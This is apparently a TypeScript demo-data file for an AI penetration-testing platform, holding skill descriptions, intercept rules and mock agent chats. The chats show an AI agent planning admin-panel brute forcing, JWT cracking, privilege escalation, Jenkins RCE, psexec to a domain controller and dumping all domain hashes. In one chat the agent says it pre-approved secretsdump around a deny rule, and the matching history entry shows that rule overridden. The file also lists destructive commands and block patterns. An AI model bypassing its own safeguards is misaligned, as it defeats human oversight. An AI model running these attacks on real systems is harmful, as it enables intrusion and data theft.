    "description": "초기 접근이나 사용 가능한 자격 증명을 확보한 뒤 후속 침투를 할 때 호출 — 권한 상승, 자격 증명 수집, 측면 이동, 도메인 내부 전문, 터널과 데이터 확보, 그리고 각 단계의 증거와 경계 규율. worker 의도가 「후속 침투/권한 상승/측면 이동/도메인/내부망」과 관련될 때 사용.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "redteam-opsec",
    "description": "행동 흔적과 소음을 통제해야 할 때(승인된 레드팀 훈련, 블루팀 대응, 차단/WAF/EDR 유발 방지) 호출 — 신원과 인프라 격리, 트래픽 리듬, 로그와 흔적 규율.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "rengine",
    "description": "reNgine-ng REST API 연동 및 Artex Strike 자산 동기화 가이드. 프로젝트/스캔 이력에서 서브도메인·엔드포인트·IP를 가져올 때 사용.",
    "license": "AGPL-3.0",
    "mcps": [
      "rengine"
    ],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "smart-contract-audit",
    "description": "대상에 Solidity/스마트 컨트랙트, Web3 DApp, 온체인 자산 관련 시스템이 포함될 때 호출 — 흔한 컨트랙트 취약점(재진입/오라클/권한/서명), 감사 도구(slither/mythril), 온체인 검증과 영향 판정.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "source-code-hunting",
    "description": "대상 소스/저장소(화이트박스 또는 유출된 소스)를 확보해 코드 감사를 할 때 호출 — 위험 sink 위치 파악, 프레임워크 패턴 식별, git 이력 발굴, 의존성 CVE, semgrep/gitleaks 사용법과 코드에서 악용 가능성까지의 검증 경로.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "src-acceptance",
    "description": "SRC 제출/고객 검수 전에 호출 — 접수 측 관점에서 취약점이 “증거 완전, 피해 검증 가능, 마스킹 없음, 재현 가능”한지 점검하고, 반려될 공백을 나열해 보완 동작을 제시.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "src-hunting",
    "description": "SRC 취약점 발굴 방법론 라이브러리(MCP/지식 베이스 강화판). 작업이 SRC/크라우드 테스트, 특정 그룹사/브랜드/도메인 발굴, 취약점 찾기, 권한 우회/인젝션/로직 취약점, JS 리버싱으로 인터페이스 찾기, WAF 우회, 취약점 보고서 작성, 화이트박스 감사와 관련될 때 호출. 「이 사이트 좀 테스트해 줘」「이 플랫폼에 취약점이 있어?」에도 적용. 로드한 뒤 색인에 따라 필요한 references/ 및 rules/의 주제 파일만 열고 전체를 통독하지 말 것.",
    "license": "AGPL-3.0",
    "mcps": [
      "shodan"
    ],
    "files": [
      "SKILL.md",
      "references",
      "rules"
    ],
    "calls": 18,
    "tasks": 4,
    "usage_agents": [
      "worker",
      "planner"
    ],
    "last_used": T("2026-07-20T09:12:00Z")
  },
  {
    "name": "vuln-hunting",
    "description": "승인된 침투 테스트에서 「능동적 취약점 발굴」을 할 때 호출 — 알려진 CVE에 의존하지 않고 대상의 실제 동작에서 새 취약점을 찾음(권한 우회, 로직 결함, 경쟁 상태, 자원 가정 오류, 조합 악용 등). 플래너가 「특정 기능/API의 미지 취약점 심층 발굴」 류의 의도를 배정하려 하거나, worker가 의심스러운 동작을 발견했지만 알려진 CVE를 찾지 못했을 때 사용.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 6,
    "tasks": 2,
    "usage_agents": [
      "worker",
      "planner"
    ],
    "last_used": T("2026-07-22T09:12:00Z")
  },
  {
    "name": "web-attack-methods",
    "description": "Web 애플리케이션의 인젝션, 인증 우회, 서버 측과 프런트엔드 취약점을 테스트할 때 호출 — SQLi/명령 인젝션/SSTI/XXE/SSRF/XSS/파일 업로드/LFI/역직렬화/JWT/OAuth/SAML/NoSQL의 검증 기법과 우회 목록. 의도가 「인젝션 테스트/권한 우회 테스트/인증 우회/셸 업로드/파일 읽기」와 관련될 때 사용.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 4,
    "tasks": 1,
    "usage_agents": [
      "worker"
    ],
    "last_used": T("2026-07-19T09:12:00Z")
  },
  {
    "name": "wireless-hardware-attack",
    "description": L("目标含 WiFi/蓝牙/无线设备、IoT 或物理硬件时调用——无线侦察、WPA 攻击路径、蓝牙/BLE、固件提取与硬件接口测试的基本路径。","Invoke when the target includes WiFi/Bluetooth/wireless devices, IoT or physical hardware — baseline paths for wireless recon, WPA attack routes, Bluetooth/BLE, firmware extraction and hardware interface testing.","Вызывать при наличии WiFi/Bluetooth/беспроводных устройств, IoT или физического железа — базовые пути радиоразведки, WPA, BLE, извлечения прошивок и тестов интерфейсов.","ターゲットに WiFi・Bluetooth・無線デバイス、IoT、物理ハードウェアが含まれる場合に呼出 — 無線偵察・WPA 攻撃経路・BLE・ファームウェア抽出・ハードウェアインターフェース検査の基本経路。","대상에 WiFi·블루투스·무선 장비, IoT 또는 물리 하드웨어가 포함될 때 호출 — 무선 정찰, WPA 공격 경로, 블루투스/BLE, 펌웨어 추출·하드웨어 인터페이스 테스트의 기본 경로."),
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "zero-day-research",
    "description": "패치 차분, 스택/오류 분석, 프로토콜 fuzz를 하거나 이상 동작에서 0day를 추론할 때 호출 — 가설 기반 연구 경로, 패치 비교 방법, 최소 재현과 영향 범위 확대.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  }
];


export const skillCalls: SkillCall[] = [
  { ts: "2026-08-20T09:12:00Z", agent_key: "worker", task_id: 42, session_id: "", args_len: 128 },
  { ts: "2026-08-20T08:03:00Z", agent_key: "planner", task_id: 42, session_id: "", args_len: 0 },
  { ts: "2026-08-19T17:55:00Z", agent_key: "worker", task_id: 37, session_id: "", args_len: 64 },
];

export const missingSkills: MissingSkill[] = [
  { skill: "jwt-forge", calls: 1, agents: ["worker"], last_used: "2026-08-20T07:20:00Z" },
];

// ── Tools ────────────────────────────────────────────────────────────────────
export const tools: Tool[] = [
  {
    key: "bash",
    system: true,
    description: "Kali 환경에서 shell 명령 실행(scope/파괴성 게이트 적용)",
    schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
    agents: ["worker", "mainagent"],
    enabled: true,
    kind: "builtin",
    calls: 1842,
  },
  {
    key: "report_finding",
    system: true,
    description: "보안 발견 항목을 보고하고 관련 노드에 연결",
    schema: {
      type: "object",
      properties: {
        vulnclass: { type: "string" },
        severity: { type: "string" },
        summary: { type: "string" },
        evidence: { type: "string" },
      },
      required: ["vulnclass", "severity", "summary"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 96,
  },
  {
    key: "upsert_asset",
    system: true,
    description: "자산 노드 기록/갱신",
    schema: { type: "object", properties: { type: { type: "string" }, value: { type: "string" } } },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 417,
  },
  {
    key: "list_goals",
    system: true,
    description: "현재 작업의 목표와 달성 상태 나열",
    schema: { type: "object", properties: {} },
    agents: ["planner"],
    enabled: true,
    kind: "builtin",
    calls: 238,
  },
  {
    key: "nuclei_scan",
    system: false,
    description: "사용자 정의: nuclei로 지정한 템플릿 실행",
    schema: {
      type: "object",
      properties: { target: { type: "string" }, template: { type: "string" } },
      required: ["target"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "command",
    exec: { command: "nuclei", args: ["-u", "{{target}}"] },
    calls: 31,
  },
];

// ── Settings ─────────────────────────────────────────────────────────────────
export const settings: Settings = {
  traffic_capture: true,
  agent_traffic_binding: false,
  llm_record: false,
  web_search_enabled: true,
  web_search_backend: "ddgs",
  brave_key_set: false,
  tavily_key_set: true,
  web_search_proxy: "",
  global_proxy: "",
  python_interpreter: "/usr/bin/python3",
  workers: 3,
  llm_pool_enabled: true,
  llm_pool_bind_fallback: false,
  noa_compaction: false,
  install_proxy: "",
  task_concurrency_enabled: false,
  task_concurrency_limit: 5,
  compaction_max_tokens: 0,
  compaction_timeout_seconds: 0,
  compaction_max_members: 0,
  compactor_profile_id: 0,
  constraints_inject_planner: true,
  constraints_inject_worker: true,
  notify_enabled: true,
  notify_public_base_url: "",
  notify_digest_interval_min: 30,
  egress_hint: "",
  egress_port_map: "",
  auto_finish_enabled: true,
  auto_finish_idle_rounds: 3,
  auto_finish_min_rounds: 5,
  auto_finish_coverage_pct: 0,
  auto_finish_max_rounds: 80,
  intent_budget_enabled: true,
  intent_budget_tokens: 3000000,
  task_budget_tokens: 0,
  task_budget_usd: 0,
  task_budget_minutes: 0,
  task_budget_warn_pct: 80,
  finding_evidence_verify: "warn",
  tool_output_injection_guard: true,
};

// ── 취약점 인텔리전스(시스템 → 취약점 인텔리전스)──────────────────────────────
export const vulnintelStatus: VulnIntelStatus = {
  enabled: true,
  nuclei_templates_dir: "/opt/artex_strike/data/nuclei-templates",
  counts: { cves: 424726, kev: 1779, pocs: 1451, epss: 310244 },
  coverage: { epss: { scored: 310244, total: 424726, pct: 73.0 } },
  sync_running: false,
  next_tick_hint: "다음 회차는 약 32분 후",
  config: {
    enabled: true,
    nvd_api_key: "",
    nvd_key_set: false,
    github_token: "",
    github_token_set: false,
    proxy: "",
    poc_enabled: true,
    epss_enabled: false,
    backfill_days: 0,
    max_runtime_minutes: 30,
    maintenance_proxy: "",
  },
  sources: [
    {
      source: "nvd",
      last_sync_at: T("2026-07-26T03:50:00Z"),
      cursor: "2026-07-26T03:50:00Z",
      total_synced: 282391,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "kev",
      last_sync_at: T("2026-07-26T03:51:00Z"),
      cursor: "",
      total_synced: 1779,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "ghsa",
      last_sync_at: T("2026-07-26T03:48:00Z"),
      cursor: "",
      total_synced: 91200,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "poc",
      last_sync_at: T("2026-07-26T03:52:00Z"),
      cursor: "",
      total_synced: 1451,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "nvd_fastlane",
      last_sync_at: T("2026-07-26T03:49:00Z"),
      cursor: "",
      total_synced: 4136,
      last_error: "",
      enabled: true,
      ok: true,
    },
  ],
  nuclei: {
    dir: "/opt/artex_strike/data/nuclei-templates",
    exists: true,
    is_git: true,
    templates: 12408,
    updated_at: T("2026-07-26T03:30:00Z"),
    hint: "템플릿 라이브러리는 인텔리전스 동기화와 함께 자동으로 갱신되며, 스캔할 때 태그로 선택합니다.",
  },
};

// ── LLM 폴링(장애 조치)──────────────────────────────────────────────────────
// demo: 활성 설정은 정상이고, 예비 설정은 방금 잔액 부족으로 회로 차단되어 냉각 중이다.
export const llmPool: LLMPoolStatus = {
  enabled: true,
  bind_fallback: false,
  chain: [
    {
      profile_id: "1",
      name: "Claude Opus 4.8",
      model: "claude-opus-4-8",
      format: "anthropic",
      priority: 0,
      active: true,
      excluded: false,
      state: "ok",
      fails: 0,
      trips: 0,
      cooldown_secs: 0,
    },
    {
      profile_id: "2",
      name: "DeepSeek V4",
      model: "deepseek-v4-flash",
      format: "openai",
      priority: 10,
      active: false,
      excluded: false,
      state: "tripped",
      fails: 0,
      trips: 1,
      cooldown_secs: 42,
      last_error: "openai: status 402: insufficient balance",
      last_at: T("2026-07-26T00:10:00Z"),
    },
  ],
};

// ── Intercept ────────────────────────────────────────────────────────────────
export const interceptRules: InterceptRule[] = [
  {
    id: 1,
    name: "파괴적 명령은 승인 필요",
    enabled: true,
    priority: 10,
    match_target: "tool_input",
    match_type: "regex",
    pattern: "rm\\s+-rf|mkfs|dd\\s+if=",
    action: "ask",
    message: "파괴적 명령이 감지되어 수동 승인이 필요합니다",
    timeout_enabled: true,
    timeout_seconds: 120,
    timeout_action: "deny",
    created_at: T("2026-07-20T10:00:00Z"),
    updated_at: T("2026-07-20T10:00:00Z"),
  },
  {
    id: 2,
    name: "외부 전송 트래픽 즉시 거부",
    enabled: true,
    priority: 20,
    match_target: "tool_input",
    match_type: "string",
    pattern: "exfil",
    action: "deny",
    message: "데이터 외부 전송 의심",
    timeout_enabled: false,
    timeout_seconds: 0,
    timeout_action: "deny",
    created_at: T("2026-07-21T10:00:00Z"),
    updated_at: T("2026-07-21T10:00:00Z"),
  },
];

export const interceptPending: InterceptPending[] = [
  {
    id: 101,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#3",
    tool_name: "bash",
    tool_input: { command: "mysqldump -h 203.0.113.10 -uroot acme_prod > /tmp/dump.sql" },
    status: "pending",
    reason: "데이터 유출 게이트: 전체 데이터베이스 내보내기는 수동 승인 필요",
    created_at: T("2026-07-26T03:58:00Z"),
  },
];

export const interceptHistory: InterceptApprovalRow[] = [
  {
    id: 90,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#1",
    tool_name: "bash",
    tool_input: { command: "dd if=/dev/zero of=/tmp/x" },
    status: "denied",
    reason: "파괴적 명령은 승인 필요",
    created_at: T("2026-07-25T20:00:00Z"),
    decided_at: T("2026-07-25T20:01:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "파괴적 명령은 승인 필요",
  },
  {
    id: 91,
    task_id: "t-acme-api",
    agent_name: "work#2",
    tool_name: "bash",
    tool_input: { command: "rm -rf /var/www/html" },
    status: "denied",
    reason: "[모델] 대상 운영 파일 삭제(D4)",
    created_at: T("2026-07-25T18:00:00Z"),
    decided_at: T("2026-07-25T18:00:05Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
  {
    id: 92,
    rule_id: 2,
    task_id: "t-acme-web",
    agent_name: "work#13",
    tool_name: "bash",
    tool_input: { command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc" },
    status: "allowed",
    reason: "외부 전송 트래픽 즉시 거부",
    created_at: T("2026-07-26T00:05:00Z"),
    decided_at: T("2026-07-26T00:06:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "외부 전송 트래픽 즉시 거부",
  },
  {
    id: 93,
    task_id: "t-acme-web",
    agent_name: "work#7",
    tool_name: "bash",
    tool_input: { command: 'mysql -e "DROP TABLE users_bak_0921"' },
    status: "pending",
    reason: "[모델] 백업 테이블로 의심되며, 운영 데이터인지 확인할 수 없음",
    created_at: T("2026-07-25T15:14:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
];

// Approval detail fixtures use harmless report-writing examples.
interceptHistory.unshift({
  id: 94,
  task_id: "t-acme-web",
  agent_name: "work#1",
  tool_name: "Write",
  tool_input: { path: "reports/summary.md", content: L("# 检查摘要\n\n本轮验证已完成，整理已有证据与后续建议。","# Verification summary\n\nThis round of validation is complete — evidence collected and next steps below.","# Резюме проверки\n\nРаунд верификации завершён — доказательства собраны, рекомендации ниже.","# 検証サマリ\n\n本ラウンドの検証は完了。既存の証跡と今後の提案を整理。","# 검증 요약\n\n이번 라운드 검증 완료. 기존 증거와 후속 권고 정리.") },
  status: "allowed",
  decision_source: "model",
  reason: "[모델] 기존 점검 결론을 로컬 보고서에 기록하며, 업무 데이터는 수정하지 않습니다.",
  created_at: T("2026-07-26T08:00:00Z"),
  decided_at: T("2026-07-26T08:00:02Z"),
  conv_title: "",
  conv_agent_key: "",
  rule_name: "",
});

export const interceptDetails: Record<number, InterceptAudit> = {
  94: {
    run_id: "demo-run-report",
    tool_use_id: "call-write-report",
    correlation: "exact",
    input_digest: "a3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458ec1234",
    user_message: "이미 완료한 점검을 정리해 결론과 증거 색인을 reports/summary.md에 기록해 주세요.\n검증 대기 항목은 유지하고 업무 데이터는 수정하지 마세요.",
    context: [
      { kind: "user", text: L("汇总本轮已有证据，生成检查摘要。","Aggregate this round's evidence into a verification summary.","Свести доказательства раунда в резюме проверки.","本ラウンドの証跡を集約し検証サマリを生成。","이번 라운드 증거를 집계해 검증 요약 생성.") },
      {
        kind: "tool_use",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: '{"path":"reports/evidence-index.json"}',
      },
      {
        kind: "tool_result",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: L("已读取 3 条证据索引。\n记录包含请求时间、结果摘要和本地文件位置。","Read 3 evidence index entries.\nRecords include request time, result summary and local file paths.","Прочитано 3 записи индекса доказательств.\nВ записях: время запроса, резюме и путь к файлу.","証跡インデックス 3 件を読み取り。\n記録には要求時刻・結果要約・ローカルパスを含む。","증거 인덱스 3개 읽음.\n기록에 요청 시각·결과 요약·로컬 파일 위치 포함."),
      },
    ],
    captured_at: T("2026-07-26T08:00:00Z"),
    initial_action: "allow",
    initial_reason: "[모델] 기존 점검 결론을 로컬 보고서에 기록하며, 업무 데이터는 수정하지 않습니다.",
    effective_action: "allow",
    config_digest: "b4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fd1234",
    profile_id: 1,
    execution_status: "succeeded",
    output: "Successfully wrote reports/summary.md\n총 68자를 기록했습니다.",
    execution_ended_at: T("2026-07-26T08:00:03Z"),
  },
  93: {
    run_id: "demo-run-review",
    tool_use_id: "call-pending-review",
    correlation: "exact",
    input_digest: "c5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670ae1234",
    user_message: "백업 테이블의 용도를 확인하고, 삭제가 필요하면 먼저 확인을 받으세요.",
    context: [],
    captured_at: T("2026-07-25T15:14:00Z"),
    initial_action: "ask",
    initial_reason: "[모델] 백업 테이블로 의심되며, 운영 데이터인지 확인할 수 없습니다.",
    profile_id: 1,
    execution_status: "not_started",
  },
};

// ── Conversations (chat) ─────────────────────────────────────────────────────
export const conversations: Conversation[] = [
  {
    id: 1,
    agent_key: "mainagent",
    title: L("acme 后台切入点讨论","Discussing the admin-panel entry point","Обсуждаем точку входа в админку","管理画面の侵入点の議論","관리자 진입점 논의"),
    llm_profile_id: 1,
    pinned: true,
    pinned_at: T("2026-07-26T04:00:00Z"),
    created_at: T("2026-07-25T10:00:00Z"),
    updated_at: T("2026-07-26T03:40:00Z"),
  },
  {
    id: 2,
    agent_key: "mainagent",
    title: L("API 越权面梳理","Mapping the API IDOR surface","Разведка поверхности IDOR в API","API越権面の整理","API IDOR 면 정리"),
    llm_profile_id: 2,
    created_at: T("2026-07-24T16:00:00Z"),
    updated_at: T("2026-07-24T17:20:00Z"),
  },
  {
    id: 3,
    agent_key: "mainagent",
    title: L("内网横向 · DMZ→域控攻击路径规划","Lateral movement: DMZ to DC attack path planning","Горизонтальное перемещение: DMZ к DC, планирование","ラテラルムーブメント：DMZ→DC 攻撃経路の計画","내부 횡적 이동 · DMZ→도메인 컨트롤러 경로 계획"),
    llm_profile_id: 1,
    created_at: T("2026-07-25T15:45:00Z"),
    updated_at: T("2026-07-26T00:25:00Z"),
  },
];

export const conversationMessages: Record<number, Activity[]> = {
  1: [
    { seq: 1, worker: "user", ts: T("2026-07-25T10:00:00Z"), kind: "user", summary: L("后台在哪，先从哪切入？","Where is the admin panel, and where do we start?","Где админка и с чего начать?","管理画面はどこ？どこから入る？","관리자는 어디에 있고 어디부터 들어가지?") },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:04Z"),
      kind: "thinking",
      summary: L("先确认 admin.acme.example 的登录页技术栈和防护（验证码/速率限制），再决定用默认口令还是字典。","First confirm the login page's stack and protections (captcha / rate limits) on admin.acme.example, then choose default credentials or a dictionary.","Сначала стек и защита страницы логина admin.acme.example (капча/лимиты), затем выбор: дефолт или словарь.","まず admin.acme.example ログインの技術スタックと防御（CAPTCHA/レート制限）を確認し、既定パスか辞書か判断。","먼저 admin.acme.example 로그인 스택·방어(캡차/속도 제한) 확인 후 기본 암호/사전 결정."),
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:06Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c11",
      summary: "curl -s https://admin.acme.example/login | grep -Eo 'element-ui|captcha|csrf'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:08Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c11",
      summary: "element-ui\ncsrf",
      detail: "Element-UI 관리 콘솔, CSRF token은 있으나 캡차가 없음.",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:20Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c12",
      summary:
        "for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code}\\n' -d 'username=x&password=y' https://admin.acme.example/login; done",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:24Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c12",
      summary: "401\\n401\\n401\\n401\\n401",
      detail: "5회 연속 시도에 잠금/캡차 없음 → 속도 제한이 없어 무차별 대입 가능.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:30Z"),
      kind: "text",
      summary:
        "결론: Element-UI 관리 콘솔이며 캡차도 속도 제한도 없습니다. 진입 순서: ① 먼저 기본 비밀번호 목록(admin/admin, admin/admin123, admin/123456)을 시도하고 ② 맞지 않으면 top1000 사전을 사용합니다. 「관리 콘솔 기본 비밀번호 테스트」를 높은 우선순위 인텐트로 work agent에 주입했습니다.",
    },
    { seq: 8, worker: "user", ts: T("2026-07-26T03:40:00Z"), kind: "user", summary: L("成了吗？","Did it work?","Получилось?","うまくいった？","됐나요?") },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-26T03:40:05Z"),
      kind: "text",
      summary:
        "성공했습니다 —— admin/admin123으로 콘솔에 바로 로그인했고, 고위험 발견 항목으로 기록해 「관리자 권한 획득」 목표 달성을 증명했습니다. 다음 단계는 사용자 데이터 읽기(목표 ②)입니다.",
    },
  ],
  2: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-24T16:00:00Z"),
      kind: "user",
      summary: L("帮我梳理下 api.acme.example 的越权面。","Map the authorization surface of api.acme.example for me.","Разбери поверхность авторизации api.acme.example.","api.acme.example の越権面を整理して。","api.acme.example 권한 면 정리해줘."),
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:05Z"),
      kind: "thinking",
      summary: L("先摸 API 的鉴权方式和几个关键端点的行为，再判断 IDOR / JWT 风险。","Map the API's auth scheme and key endpoint behaviour first, then judge IDOR / JWT risk.","Сначала схема авторизации API и поведение ключевых эндпоинтов, затем оценка IDOR/JWT.","まず API の認証方式と主要エンドポイントの挙動を把握し、IDOR/JWT リスクを判断。","먼저 API 인증 방식·핵심 엔드포인트 동작 파악 후 IDOR/JWT 위험 판단."),
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:10Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c21",
      summary: "curl -s https://api.acme.example/v1/users/me -H 'Authorization: Bearer <self>' | jq '{id,role}'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c21",
      summary: '{ "id": 42, "role": "user" }',
      detail: "일반 사용자 token을 사용할 수 있음.",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:30Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c22",
      summary: L("echo '<jwt>' | cut -d. -f1 | base64 -d; # 看算法","echo '<jwt>' | cut -d. -f1 | base64 -d; # inspect the algorithm","echo '<jwt>' | cut -d. -f1 | base64 -d; # посмотреть алгоритм","echo '<jwt>' | cut -d. -f1 | base64 -d; # アルゴリズム確認","echo '<jwt>' | cut -d. -f1 | base64 -d; # 알고리즘 확인"),
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:31Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c22",
      summary: '{"alg":"HS256","typ":"JWT"}',
      detail: "HS256 대칭 서명이며, 키가 약하면 오프라인 무차별 대입으로 위조 가능.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-24T16:01:00Z"),
      kind: "text",
      summary:
        "권한 우회 표면은 두 가지입니다. ① /v1/orders?id=는 자동 증가하는 숫자 id → 전형적인 IDOR이므로, id를 바꿔 타인의 주문을 읽어 봅니다. ② JWT가 HS256을 사용하므로 john/hashcat으로 키를 크랙해 봅니다 → 임의의 sub를 위조해 권한을 우회할 수 있습니다. 두 가지를 각각 인텐트로 만들었습니다. IDOR부터 하는 것을 권장합니다(비용이 낮고 영향이 직접적).",
    },
  ],
  3: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-25T15:45:00Z"),
      kind: "user",
      summary: L("shell 拿到了，接下来怎么打内网？","Got the shell — how do we move into the internal network?","Шелл есть — как идём внутрь сети?","シェル確保。次は内部ネットワークへどう攻める？","셸 확보. 다음은 내부망 어떻게?"),
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-25T15:45:05Z"),
      kind: "thinking",
      summary: L("www-data 权限不够做内网横向，先看本地提权；拿 root 后以 DMZ 为 pivot 做存活发现。","www-data lacks rights for lateral movement — check local escalation first; with root, pivot through the DMZ for host discovery.","Прав www-data не хватает для lateral — сначала локальное повышение; с root — pivot и обнаружение хостов.","www-data では内部横展開が不可。まずローカル昇格。root 取得後 DMZ を pivot に生存発見。","www-data 권한으로 횡이동 불가. 로컬 승격 먼저. root 확보 후 DMZ pivot으로 생존 발견."),
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T15:45:10Z"),
      kind: "text",
      summary:
        "첫 단계는 권한 상승입니다. sudo -l에 비밀번호 없이 쓸 수 있는 python3가 있으므로 바로 root로 올립니다. 그런 다음 DMZ를 발판으로 내부망 생존 스캔(fscan)을 하고, 도메인 컨트롤러와 CI/CD 서버를 중점적으로 찾습니다.",
    },
    {
      seq: 4,
      worker: "user",
      ts: T("2026-07-25T21:05:00Z"),
      kind: "user",
      summary: L("内网扫到了 3 台，Jenkins 8080 开着，有戏吗？","Scanned 3 internal hosts, Jenkins 8080 is open — anything promising?","Внутри 3 хоста, Jenkins 8080 открыт — есть перспективы?","内部で 3 台スキャン、Jenkins 8080 が開いてる。いけそう？","내부 3대 스캔, Jenkins 8080 열려 있음. 가능성 있나?"),
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:08Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c31",
      summary: "proxychains curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c31",
      summary: "200",
      detail: "/script에 인증 없이 바로 접근할 수 있음.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:20Z"),
      kind: "text",
      summary:
        "가능성이 있습니다 —— Script Console에 인증이 없어 바로 Groovy RCE가 됩니다. worker가 이 호스트를 우선 공략하도록 힌트를 주입했습니다. 장악한 뒤에는 자격 증명 저장소를 확인하십시오. 도메인 계정이 있을 수 있습니다.",
    },
    {
      seq: 8,
      worker: "user",
      ts: T("2026-07-25T23:25:00Z"),
      kind: "user",
      summary: L("域账号拿到了，svc_deploy 是 Domain Admins，直接上域控？","We have a domain account — svc_deploy is in Domain Admins. Go straight for the DC?","Доменная УЗ есть — svc_deploy в Domain Admins. Сразу на контроллер домена?","ドメインアカウントを確保。svc_deploy は Domain Admins。直接 DC へ？","도메인 계정 확보. svc_deploy가 Domain Admins. 바로 DC로?"),
    },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-25T23:25:10Z"),
      kind: "text",
      summary:
        "네. svc_deploy + Domain Admins = psexec로 DC01을 바로 장악할 수 있습니다. 확보한 뒤 secretsdump로 도메인 전체 해시를 내보내면 마무리됩니다. secretsdump는 차단 규칙에 걸리므로 미리 통과시켜 두었습니다.",
    },
    { seq: 10, worker: "user", ts: T("2026-07-26T05:00:00Z"), kind: "user", summary: L("靶标拿下了，攻击链总结一下。","The objective is taken — summarize the attack chain.","Цель взята — обобщи цепочку атаки.","標的を確保した。攻撃チェーンをまとめて。","표적 확보. 공격 체인 요약해줘.") },
    {
      seq: 11,
      worker: "mainagent",
      ts: T("2026-07-26T05:00:12Z"),
      kind: "text",
      summary:
        "전체 킬 체인:\n1. .git 유출→소스 화이트박스+하드코딩된 자격 증명\n2. shop Fastjson RCE→DMZ 리버스 셸\n3. sudo 권한 상승→root 거점\n4. 내부망 발견→DC01/FS01/Jenkins\n5. Jenkins 미인증→도메인 자격 증명 svc_deploy 추출\n6. Kerberoasting→svc_sql 크랙\n7. svc_deploy∈Domain Admins→psexec DC01→secretsdump 도메인 전체 해시\n\n목표 5개 중 3개 달성, 2개 진행 중. 발견 항목 17개(심각 2/높음 8/중간 5/낮음 2).",
    },
  ],
};

// ── 자산 테스트 커버리지(/tasks/{id}/coverage)──
export const coverage = {
  enabled: true,
  scope_rows: 4,
